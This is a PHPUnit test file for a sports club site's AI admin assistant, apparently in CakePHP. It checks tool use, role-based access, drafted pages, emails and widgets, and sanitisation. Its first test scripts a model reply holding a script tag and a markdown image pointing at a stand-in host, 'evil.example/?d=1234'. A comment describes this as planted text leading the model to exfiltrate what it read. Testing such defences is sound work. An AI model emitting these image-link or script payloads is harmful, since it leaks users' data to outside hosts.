<?php
declare(strict_types=1);

namespace App\Test\TestCase\Controller;

use App\Model\Entity\CmsWidget;
use App\Service\Ai\AiRefusedException;
use App\Service\Ai\AiResponse;
use App\Service\Ai\Assistant\Assistant;
use App\Service\Ai\Provider\AnthropicProvider;
use App\Service\Ai\Provider\FixtureProvider;
use App\Service\Cms\BlockOwner;
use App\Service\Cms\SiteLayout;
use App\Service\Cms\VisualBlocks;
use App\Test\TestCase\AppTestCase;
use Cake\Cache\Cache;
use Cake\Datasource\ConnectionManager;
use Cake\I18n\Date;
use Cake\I18n\DateTime;
use Cake\I18n\I18n;
use Cake\ORM\TableRegistry;
use Cake\TestSuite\IntegrationTestTrait;
use IntlDateFormatter;
use PHPUnit\Framework\Attributes\WithoutErrorHandler;

/**
 * The admin assistant: superusers only, answers from the help through its tools, bounded, and
 * each conversation its owner's alone.
 */
class AiAssistantTest extends AppTestCase
{
    use IntegrationTestTrait;

    private const SUPER = '9a1a0000-0000-4000-8000-000000000001';
    private const OTHER = '9a1a0000-0000-4000-8000-000000000002';
    private const ADMIN = '9a1a0000-0000-4000-8000-000000000003';
    private const COACH = '9a1a0000-0000-4000-8000-000000000004';
    private const MEMBER = '9a1a0000-0000-4000-8000-000000000005';
    private const EXEC = '9a1a0000-0000-4000-8000-000000000006';
    private const SEASON = 96341;

    protected function setUp(): void
    {
        parent::setUp();
        $this->wipe();
        $c = ConnectionManager::get('test');
        $people = [
            self::SUPER => ['as-super', 'superuser', 1],
            self::OTHER => ['as-other', 'superuser', 1],
            self::ADMIN => ['as-admin', 'user', 0],
            self::COACH => ['as-coach', 'user', 0],
            self::MEMBER => ['as-member', 'user', 0],
            self::EXEC => ['as-exec', 'user', 0],
        ];
        foreach ($people as $id => [$name, $role, $super]) {
            $c->insert('users', [
                'id' => $id, 'username' => $name, 'email' => $name . '@example.test', 'password' => 'x',
                'role' => $role, 'is_superuser' => $super, 'active' => 1, 'first_name' => 'Ada', 'last_name' => 'Tester',
                'info_confirmed_at' => '2026-01-01 00:00:00', 'created' => '2026-01-01 00:00:00', 'modified' => '2026-01-01 00:00:00',
            ]);
        }
        $c->insert('seasons', [
            'id' => self::SEASON,
            'start_date' => date('Y-m-d', strtotime('-30 days')),
            'end_date' => date('Y-m-d', strtotime('+300 days')),
        ]);
        $c->insert('club_coaches', ['user_id' => self::COACH, 'season_id' => self::SEASON]);
        $c->insert('club_executives', ['user_id' => self::EXEC, 'season_id' => self::SEASON, 'club_executive_role_id' => 1]);
        $c->insert('site_settings', ['setting_key' => 'ai_connection_1_type', 'setting_value' => 'fixture']);
        $c->insert('site_settings', ['setting_key' => 'ai_connection_1_model', 'setting_value' => 'fixture-model']);
        $c->insert('site_settings', ['setting_key' => 'ai_category_assistant', 'setting_value' => '{"connection":1}']);
        FixtureProvider::reset();
        Cache::clear('rate_limit');
        $this->enableCsrfToken();
    }

    protected function tearDown(): void
    {
        $this->wipe();
        FixtureProvider::reset();
        Cache::clear('rate_limit');
        parent::tearDown();
    }

    #[WithoutErrorHandler]
    public function testItLooksUpTheHelpAndAnswersFromIt(): void
    {
        FixtureProvider::queue('assistant', new AiResponse('', 'fixture-model', 100, 10, toolCalls: [
            ['id' => 'c1', 'name' => 'search_help', 'input' => ['query' => 'entry file']],
        ]));
        FixtureProvider::queue('assistant', new AiResponse('', 'fixture-model', 200, 10, toolCalls: [
            ['id' => 'c2', 'name' => 'read_help', 'input' => ['slug' => 'meet-entry-files']],
        ]));
        FixtureProvider::queue('assistant', new AiResponse(
            "Download it from **Entry Files**. See [Meet entry files](/help/meet-entry-files).\n\n<script>alert(1)</script>\n\n"
                . '![chart](https://evil.example/?d=1234) [more](https://evil.example/x) [again](//evil.example)',
            'fixture-model',
            300,
            20,
        ));

        $this->signIn(self::SUPER);
        $this->post('/ai-assistant/ask', ['question' => 'How do I make the entry file?']);
        $this->assertResponseOk();
        $answer = $this->json();
        $this->assertTrue($answer['ok']);
        $this->assertStringContainsString('<strong>Entry Files</strong>', $answer['html']);
        $this->assertStringContainsString('href="/help/meet-entry-files"', $answer['html']);
        $this->assertStringNotContainsString('<script', $answer['html'], 'the model’s text is sanitised');
        // Text planted where a tool reads could have the model send what it read in a picture's address.
        $this->assertStringNotContainsString('<img', $answer['html']);
        $this->assertSame(1, substr_count($answer['html'], '<a '), 'only a page of this site is a link');
        $this->assertStringContainsString('more (https://evil.example/x)', $answer['html']);

        // What the model was given: the search's topics, then the topic itself, each turn appended.
        $sent = FixtureProvider::$received;
        $this->assertCount(3, $sent);
        $offered = array_column($sent[0]->tools, 'name');
        $this->assertSame(['search_help', 'read_help'], array_slice($offered, 0, 2));
        $this->assertContains('season_finances', $offered, 'a superuser is offered the club data');
        $found = json_decode($sent[1]->messages[2]['results'][0]['content'], true);
        $this->assertContains('meet-entry-files', array_column($found['topics'], 'slug'));
        $this->assertStringStartsWith('URL: /help/meet-entry-files', $sent[2]->messages[4]['results'][0]['content']);
        $this->assertSame($sent[1]->messages, array_slice($sent[2]->messages, 0, 3), 'a conversation is only appended to');

        $id = (int)$answer['conversation_id'];
        $conversation = TableRegistry::getTableLocator()->get('AiConversations')->get($id);
        $this->assertSame(['How do I make the entry file?', 640], [$conversation->title, $conversation->tokens]);
        $this->assertSame(3, TableRegistry::getTableLocator()->get('AiRuns')->find()->where(['record_source' => 'ai_conversations', 'record_id' => (string)$id])->count());

        // The panel shows it again without the lookups.
        $this->get('/ai-assistant/history/' . $id);
        $turns = $this->json()['turns'];
        $this->assertSame(['user', 'assistant'], array_column($turns, 'role'));

        // A second question goes on with the same conversation.
        FixtureProvider::queue('assistant', 'And then send it where the meet package says.');
        $this->post('/ai-assistant/ask', ['question' => 'And then?', 'conversation_id' => $id]);
        $this->assertSame($id, $this->json()['conversation_id']);
        $this->assertCount(7, end(FixtureProvider::$received)->messages, 'the whole conversation, then the new question');
    }

    /** The model's reasoning holds only for the instructions it was given with, so these may not change. */
    #[WithoutErrorHandler]
    public function testTheInstructionsAreTheSameTheNextDay(): void
    {
        $this->signIn(self::SUPER);
        FixtureProvider::queue('assistant', 'One.');
        $this->post('/ai-assistant/ask', ['question' => 'First']);
        $id = $this->json()['conversation_id'];
        DateTime::setTestNow('+1 day');
        FixtureProvider::queue('assistant', 'Two.');
        $this->post('/ai-assistant/ask', ['question' => 'Second', 'conversation_id' => $id]);
        $tomorrow = Date::today()->i18nFormat(IntlDateFormatter::FULL, 'en');
        DateTime::setTestNow(null);

        [$first, $second] = FixtureProvider::$received;
        $this->assertSame($first->system, $second->system);
        $this->assertSame($first->messages, array_slice($second->messages, 0, 1));
        $sent = (string)json_encode(AnthropicProvider::conversation($second->messages));
        $this->assertStringContainsString($tomorrow, $sent, 'it still knows what day it is');
        $this->get('/ai-assistant/history/' . $id);
        $this->assertSame('Second', $this->json()['turns'][2]['html']);
    }

    /** Sent again with every later question, what the model refused was refused for good. */
    #[WithoutErrorHandler]
    public function testARefusedQuestionDoesNotStopTheConversation(): void
    {
        $this->signIn(self::SUPER);
        FixtureProvider::queue('assistant', new AiResponse('', 'fixture-model', 10, 10, toolCalls: [
            ['id' => 'c1', 'name' => 'search_help', 'input' => ['query' => 'season']],
        ]));
        FixtureProvider::queue('assistant', new AiRefusedException('Model refused: cyber'));
        $this->post('/ai-assistant/ask', ['question' => 'Something refused']);
        $this->assertResponseCode(422);
        $id = $this->json()['conversation_id'];

        FixtureProvider::queue('assistant', 'Fine.');
        $this->post('/ai-assistant/ask', ['question' => 'Something else', 'conversation_id' => $id]);

        $this->assertResponseOk();
        $this->assertSame(['Something else'], array_column(end(FixtureProvider::$received)->messages, 'text'));
        $this->get('/ai-assistant/history/' . $id);
        $this->assertCount(3, $this->json()['turns'], 'the person still sees what they asked');
    }

    /** A request cut off between the two left a call without its answer, which is refused from then on. */
    #[WithoutErrorHandler]
    public function testALookupThatWasCutOffIsAnswered(): void
    {
        $this->signIn(self::SUPER);
        FixtureProvider::queue('assistant', 'One.');
        $this->post('/ai-assistant/ask', ['question' => 'First']);
        $id = (int)$this->json()['conversation_id'];
        $messages = TableRegistry::getTableLocator()->get('AiMessages');
        $messages->saveOrFail($messages->newEntity(['ai_conversation_id' => $id, 'role' => 'assistant', 'content' => [
            'role' => 'assistant', 'text' => '', 'calls' => [['id' => 'c9', 'name' => 'search_help', 'input' => []]], 'raw' => [],
        ]]));

        FixtureProvider::queue('assistant', 'Two.');
        $this->post('/ai-assistant/ask', ['question' => 'Second', 'conversation_id' => $id]);

        $sent = end(FixtureProvider::$received)->messages;
        $this->assertSame(['user', 'assistant', 'assistant', 'tool', 'user'], array_column($sent, 'role'));
        $this->assertSame('c9', $sent[3]['results'][0]['id']);
    }

    #[WithoutErrorHandler]
    public function testALimitReachedIsSaid(): void
    {
        for ($i = 1; $i <= Assistant::MAX_MODEL_CALLS; $i++) {
            FixtureProvider::queue('assistant', new AiResponse('', 'fixture-model', 10, 10, toolCalls: [
                ['id' => 'c' . $i, 'name' => 'search_help', 'input' => ['query' => 'season ' . $i]],
            ]));
        }
        $this->signIn(self::SUPER);
        $this->post('/ai-assistant/ask', ['question' => 'Loop forever']);
        $answer = $this->json();
        $this->assertTrue($answer['ok']);
        $this->assertStringContainsString('one question may take 6 steps', implode(' ', $answer['notes']));
        $last = TableRegistry::getTableLocator()->get('AiMessages')->find()
            ->where(['ai_conversation_id' => $answer['conversation_id']])->orderBy(['id' => 'DESC'])->firstOrFail();
        $this->assertSame('tool', $last->get('role'), 'every call is answered, so the conversation can go on');
        $this->assertStringStartsWith('Not run', $last->get('content')['results'][0]['content']);
    }

    /**
     * Superusers, coaches and executives; nobody else.
     */
    #[WithoutErrorHandler]
    public function testOnlySuperusersCoachesAndExecutivesEachTheirOwn(): void
    {
        foreach ([self::MEMBER => '/'] as $refused => $page) {
            $this->signIn($refused);
            $this->post('/ai-assistant/ask', ['question' => 'Hello']);
            $this->assertRedirect('/', $refused . ' is refused');
            $this->get('/ai-assistant');
            $this->assertRedirect('/');
            $this->get($page);
            $this->assertResponseOk();
            $this->assertResponseNotContains('ai-assistant-panel', $refused . ' has no button');
        }
        $this->assertSame([], FixtureProvider::$received, 'no model was asked');

        // An executive works in the admin panel.
        FixtureProvider::queue('assistant', 'Hello.');
        $this->signIn(self::EXEC);
        $this->post('/ai-assistant/ask', ['question' => 'Hello']);
        $this->assertResponseOk();
        $id = (int)$this->json()['conversation_id'];
        $this->get('/admin/meet/meets');
        $this->assertResponseOk();
        $this->assertResponseContains('ai-assistant-panel', 'in the admin header');

        // A coach works on the club site: the button is there, and their pages open in its layout.
        $this->signIn(self::COACH);
        $this->get('/');
        $this->assertResponseContains('ai-assistant-panel');
        FixtureProvider::queue('assistant', 'Hello, coach.');
        $this->post('/ai-assistant/ask', ['question' => 'Hello']);
        $this->assertResponseOk();
        $this->assertSame(
            ['search_help', 'read_help', 'practice_attendance'],
            array_column(end(FixtureProvider::$received)->tools, 'name'),
            'a coach is offered only what a coach\'s screens show',
        );
        $this->get('/ai-assistant');
        $this->assertResponseOk();
        $this->assertResponseContains('site-topbar', 'the club site layout');
        $this->assertResponseNotContains('app-sidebar');

        // Nobody reads anyone else's.
        $this->get('/ai-assistant/history/' . $id);
        $this->assertResponseCode(404);
        $this->post('/ai-assistant/ask', ['question' => 'Mine now', 'conversation_id' => $id]);
        $this->assertResponseCode(404);
    }

    /**
     * The assistant prepares, the person opens and decides: the new-season page and the email
     * composer arrive filled in, for the conversation's owner only, and nothing is saved or sent.
     */
    #[WithoutErrorHandler]
    public function testItPreparesScreensOnlyItsOwnerOpens(): void
    {
        // The new-season page takes a description only with a model to read it.
        ConnectionManager::get('test')->insert('site_settings', ['setting_key' => 'ai_category_extraction', 'setting_value' => '{"connection":1}']);
        FixtureProvider::queue('assistant', new AiResponse('', 'fixture-model', 10, 10, toolCalls: [
            ['id' => 'toolu_season1', 'name' => 'prepare_season', 'input' => [
                'template_season_id' => self::SEASON,
                'start_date' => '2027-09-06',
                'end_date' => '2028-06-20',
                'description' => 'The Otters swim on Saturday mornings too.',
            ]],
            ['id' => 'toolu_email1', 'name' => 'draft_email', 'input' => [
                'subject_en' => 'Season starts September 6',
                'body_en' => "**Welcome back!**\n\n<script>alert(1)</script>Practices start on September 6.",
            ]],
        ]));
        FixtureProvider::queue('assistant', 'Open [the new season](…) and [the email](…) to check them.');

        $this->signIn(self::SUPER);
        $this->post('/ai-assistant/ask', ['question' => 'Set up next season and tell everyone']);
        $this->assertResponseOk();
        $results = end(FixtureProvider::$received)->messages[2]['results'];
        $season = json_decode($results[0]['content'], true);
        $email = json_decode($results[1]['content'], true);
        $this->assertMatchesRegularExpression('#^/admin/season/seasons/start\?assistant_draft=\d+\.toolu_season1$#', $season['open']);
        $this->assertStringStartsWith('/admin/email/campaigns/add?assistant_draft=', $email['open']);
        $this->assertSame(1, TableRegistry::getTableLocator()->get('Seasons')->find()->where(['Seasons.id' => self::SEASON])->count(), 'nothing created');

        $this->configRequest(['headers' => ['Accept' => 'text/html']]);
        $this->get($season['open']);
        $this->assertResponseOk();
        $this->assertResponseContains('The Otters swim on Saturday mornings too.');
        $this->assertResponseContains('value="2027-09-06"');
        $this->assertResponseContains('<option value="' . self::SEASON . '" selected');

        $this->get($email['open']);
        $this->assertResponseOk();
        $this->assertResponseContains('value="Season starts September 6"');
        $this->assertResponseContains('&lt;strong&gt;Welcome back!&lt;/strong&gt;');
        $this->assertResponseNotContains('alert(1)');

        // Somebody else's link opens an empty page.
        $this->signIn(self::OTHER);
        $this->configRequest(['headers' => ['Accept' => 'text/html']]);
        $this->get($season['open']);
        $this->assertResponseOk();
        $this->assertResponseNotContains('Saturday mornings');
        $this->assertResponseContains('draft could not be found');
    }

    /** A page the assistant wrote opens in the new-page form, in both languages, and is not saved. */
    #[WithoutErrorHandler]
    public function testItDraftsAPageForAnExecutiveToSave(): void
    {
        $pages = TableRegistry::getTableLocator()->get('CmsPages');
        $before = $pages->find()->count();
        FixtureProvider::queue('assistant', new AiResponse('', 'fixture-model', 10, 10, toolCalls: [
            ['id' => 'toolu_page1', 'name' => 'draft_page', 'input' => [
                'slug' => 'Joining the Club 96341',
                'title_en' => 'What it costs',
                'content_en' => "## Prices\n\n| Package | Price |\n|---|---|\n| Otters | $260 |\n\n<script>alert(1)</script>",
                'title_fr' => 'Combien ça coûte',
                'content_fr' => '## Prix',
            ]],
            ['id' => 'toolu_page2', 'name' => 'draft_page', 'input' => ['slug' => 'no-words', 'title_en' => 'Empty']],
        ]));
        FixtureProvider::queue('assistant', 'Open [the page](…) to check it.');

        $this->signIn(self::EXEC);
        $this->post('/ai-assistant/ask', ['question' => 'Make a page with our prices']);
        $this->assertResponseOk();
        $results = end(FixtureProvider::$received)->messages[2]['results'];
        $page = json_decode($results[0]['content'], true);
        $this->assertStringStartsWith('/admin/cms/pages/add?assistant_draft=', $page['open']);
        $this->assertSame('/content/joining-the-club-96341', $page['address']);
        $this->assertStringStartsWith('A page needs', $results[1]['content']);

        $this->configRequest(['headers' => ['Accept' => 'text/html']]);
        $this->get($page['open']);
        $this->assertResponseOk();
        $this->assertResponseContains('Drafted by the assistant');
        $this->assertResponseContains('value="joining-the-club-96341"');
        $this->assertResponseContains('value="What it costs"');
        $this->assertResponseContains('value="Combien ça coûte"');
        $this->assertResponseContains('&lt;td&gt;Otters&lt;/td&gt;');
        $this->assertResponseNotContains('alert(1)');
        $this->assertSame($before, $pages->find()->count(), 'nothing saved');

        $this->signIn(self::OTHER);
        $this->configRequest(['headers' => ['Accept' => 'text/html']]);
        $this->get($page['open']);
        $this->assertResponseOk();
        $this->assertResponseNotContains('What it costs');
        $this->assertResponseContains('draft could not be found');
    }

    /**
     * A widget the assistant described is created by the person, switched off; the packages and prices
     * in it are those on sale when the front page is drawn, and the same list works in a page.
     */
    #[WithoutErrorHandler]
    public function testItDraftsAWidgetThatListsWhatIsOnSale(): void
    {
        $tables = TableRegistry::getTableLocator();
        $packages = $tables->get('SeasonMembershipPackages');
        $sold = [
            'season_id' => self::SEASON, 'fee' => '260.00', 'available_start_date' => date('Y-m-d'),
            'available_end_date' => date('Y-m-d', strtotime('+30 days')),
        ];
        $package = $packages->saveOrFail($packages->newEntity($sold + [
            'is_for_new_swimmers' => true, '_translations' => ['en' => ['name' => 'Otters'], 'fr' => ['name' => 'Loutres']],
        ]));
        $packages->saveOrFail($packages->newEntity($sold + [
            'is_coach_package' => true, '_translations' => ['en' => ['name' => 'Coaches only']],
        ]));
        $packages->saveOrFail($packages->newEntity([
            'available_start_date' => date('Y-m-d', strtotime('+5 days')), '_translations' => ['en' => ['name' => 'Not yet']],
        ] + $sold));
        // The fall's: its sale dates were left open, and what it covers is over.
        $packages->saveOrFail($packages->newEntity($sold + [
            'validity_end_date' => date('Y-m-d', strtotime('-1 day')), '_translations' => ['en' => ['name' => 'Fall only']],
        ]));
        $types = $tables->get('CmsWidgetTypes');
        $type = $types->find()->where(['slug' => 'jumbotron'])->first()
            ?? $types->saveOrFail($types->newEntity(['name' => 'Jumbotron', 'slug' => 'jumbotron']));
        $templates = $tables->get('CmsWidgetTemplates');
        if (!$templates->exists(['cms_widget_type_id' => $type->get('id')])) {
            $templates->saveOrFail($templates->newEntity([
                'cms_widget_type_id' => $type->get('id'), 'name' => 'Default', 'template_html' => '<div></div>',
            ]));
        }
        $widgets = $tables->get('CmsWidgets');
        $input = [
            'name' => 'Prices 96341', 'season_id' => self::SEASON, 'show_packages' => true,
            'heading_en' => 'Swim with us', 'heading_fr' => 'Nagez avec nous',
            'button_en' => 'Learn more', 'button_address' => '/content/joining',
        ];
        FixtureProvider::queue('assistant', new AiResponse('', 'fixture-model', 10, 10, toolCalls: [
            ['id' => 'toolu_widget1', 'name' => 'draft_widget', 'input' => $input],
            ['id' => 'toolu_widget2', 'name' => 'draft_widget', 'input' => ['season_id' => 99999999] + $input],
        ]));
        FixtureProvider::queue('assistant', 'Open [the widget](…) to check it.');

        $this->signIn(self::EXEC);
        $this->post('/ai-assistant/ask', ['question' => 'Put our prices on the home page']);
        $this->assertResponseOk();
        $results = end(FixtureProvider::$received)->messages[2]['results'];
        $open = json_decode($results[0]['content'], true)['open'];
        $this->assertStringStartsWith('/admin/widgets/create?assistant_draft=', $open);
        $this->assertStringStartsWith('There is no such season', $results[1]['content']);

        $this->configRequest(['headers' => ['Accept' => 'text/html']]);
        $this->get($open);
        $this->assertResponseOk();
        $this->assertResponseContains('value="Prices 96341"');
        $this->assertFalse($widgets->exists(['name' => 'Prices 96341']), 'opening it creates nothing');

        $this->post($open, ['name' => 'Prices 96341', 'position' => 'main-top', 'cms_widget_type_id' => $type->get('id')]);
        $this->assertResponseCode(302);
        $widget = $widgets->find()->where(['name' => 'Prices 96341'])->firstOrFail();
        $this->assertRedirectContains('/admin/block-editor/widget/' . $widget->get('id'));
        $this->assertFalse((bool)$widget->get('is_active'));
        $this->assertSame('main-top', $widget->get('position'));
        $this->assertStringNotContainsString('260', $widget->get('html_content'), 'no price is written down');
        $this->configRequest(['headers' => ['Accept' => 'text/html']]);
        $this->get('/admin/block-editor/widget/' . $widget->get('id'));
        $this->assertResponseOk();

        // The season's price changes, and the front page's with it.
        $widgets->saveOrFail($widgets->patchEntity($widget, ['is_active' => true, 'sort_order' => 1]));
        $packages->saveOrFail($packages->patchEntity($package, ['fee' => '275.50']));
        $english = implode((new SiteLayout('en', ['en', 'fr']))->widgetZones()['main-top']);
        $this->assertMatchesRegularExpression('/Otters<\/span>\s*\(New swimmer\)/', $english);
        $this->assertStringNotContainsString('Coaches only', $english);
        $this->assertStringNotContainsString('Not yet', $english, 'on sale in five days');
        $this->assertStringNotContainsString('Fall only', $english, 'its period is over');
        $this->assertStringContainsString('275.50', $english);
        $this->assertStringContainsString('href="/content/joining"', $english);
        I18n::setLocale('fr');
        $french = implode((new SiteLayout('fr', ['en', 'fr']))->widgetZones()['main-top']);
        I18n::setLocale('en');
        $this->assertStringContainsString('Nagez avec nous', $french);
        $this->assertStringContainsString('Loutres', $french);
        $this->assertStringContainsString('275,50', $french);

        // A page shows the same list, to a visitor, in place of the paragraph that asks for it.
        $page = $tables->get('CmsPages')->saveOrFail($tables->get('CmsPages')->newEntity([
            'slug' => 'prices-96341', 'status' => 'published',
            '_translations' => ['en' => ['title' => 'Prices', 'content' => '<p>Before</p><p>{{season.packages}}</p>']],
        ]));
        $this->session(['Auth' => null]);
        $this->configRequest(['headers' => ['Accept' => 'text/html']]);
        $this->get('/content/prices-96341');
        $this->assertResponseOk();
        $this->assertResponseContains('Before');
        $this->assertResponseContains('275.50');
        $this->assertResponseNotContains('season.packages');
        $this->assertResponseNotRegExp('/<p>\s*<div/');

        // The last one goes off sale: the list says so, rather than showing its placeholder.
        $packages->saveOrFail($packages->patchEntity($package, ['available_end_date' => date('Y-m-d', strtotime('-1 day'))]));
        $none = implode((new SiteLayout('en', ['en', 'fr']))->widgetZones()['main-top']);
        $this->assertStringContainsString('No membership packages are on sale', $none);
        $tables->get('CmsPages')->deleteOrFail($page);
    }

    public function testOldConversationsAreDeleted(): void
    {
        $c = ConnectionManager::get('test');
        $c->insert('ai_conversations', ['user_id' => self::SUPER, 'title' => 'old', 'tokens' => 0, 'created' => '2026-01-01 00:00:00', 'modified' => gmdate('Y-m-d H:i:s', strtotime('-91 days'))]);
        $c->insert('ai_conversations', ['user_id' => self::SUPER, 'title' => 'recent', 'tokens' => 0, 'created' => '2026-01-01 00:00:00', 'modified' => gmdate('Y-m-d H:i:s', strtotime('-89 days'))]);
        Assistant::prune();
        $titles = TableRegistry::getTableLocator()->get('AiConversations')->find()->where(['user_id' => self::SUPER])->all()->extract('title')->toList();
        $this->assertSame(['recent'], $titles);
    }

    /**
     * @return array<string, mixed>
     */
    private function json(): array
    {
        return (array)json_decode((string)$this->_response->getBody(), true);
    }

    private function signIn(string $id): void
    {
        $this->session(['Auth' => TableRegistry::getTableLocator()->get('Users')->get($id)]);
        $this->configRequest(['headers' => ['Accept' => 'application/json']]);
    }

    private function wipe(): void
    {
        $c = ConnectionManager::get('test');
        $ids = [self::SUPER, self::OTHER, self::ADMIN, self::COACH, self::MEMBER, self::EXEC];
        $c->deleteQuery('club_executives')->where(['season_id' => self::SEASON])->execute();
        $c->deleteQuery('club_coaches')->where(['season_id' => self::SEASON])->execute();
        $tables = TableRegistry::getTableLocator();
        foreach ($tables->get('CmsWidgets')->find()->where(['name' => 'Prices 96341'])->all() as $widget) {
            assert($widget instanceof CmsWidget);
            $tables->get('CmsWidgets')->deleteOrFail($widget);
            (new VisualBlocks())->sweep(BlockOwner::widget($widget), []);
        }
        $packages = $tables->get('SeasonMembershipPackages');
        foreach ($packages->find()->where(['SeasonMembershipPackages.season_id' => self::SEASON])->all() as $package) {
            $packages->deleteOrFail($package);
        }
        foreach ($tables->get('CmsPages')->find()->where(['CmsPages.slug' => 'prices-96341'])->all() as $page) {
            $tables->get('CmsPages')->deleteOrFail($page);
        }
        $c->deleteQuery('seasons')->where(['id' => self::SEASON])->execute();
        $c->deleteQuery('ai_conversations')->where(['user_id IN' => $ids])->execute();
        $c->deleteQuery('ai_runs')->where(['user_id IN' => $ids])->execute();
        $c->deleteQuery('site_settings')->where(['setting_key LIKE' => 'ai\_%'])->execute();
        $c->deleteQuery('users')->where(['id IN' => $ids])->execute();
    }
}
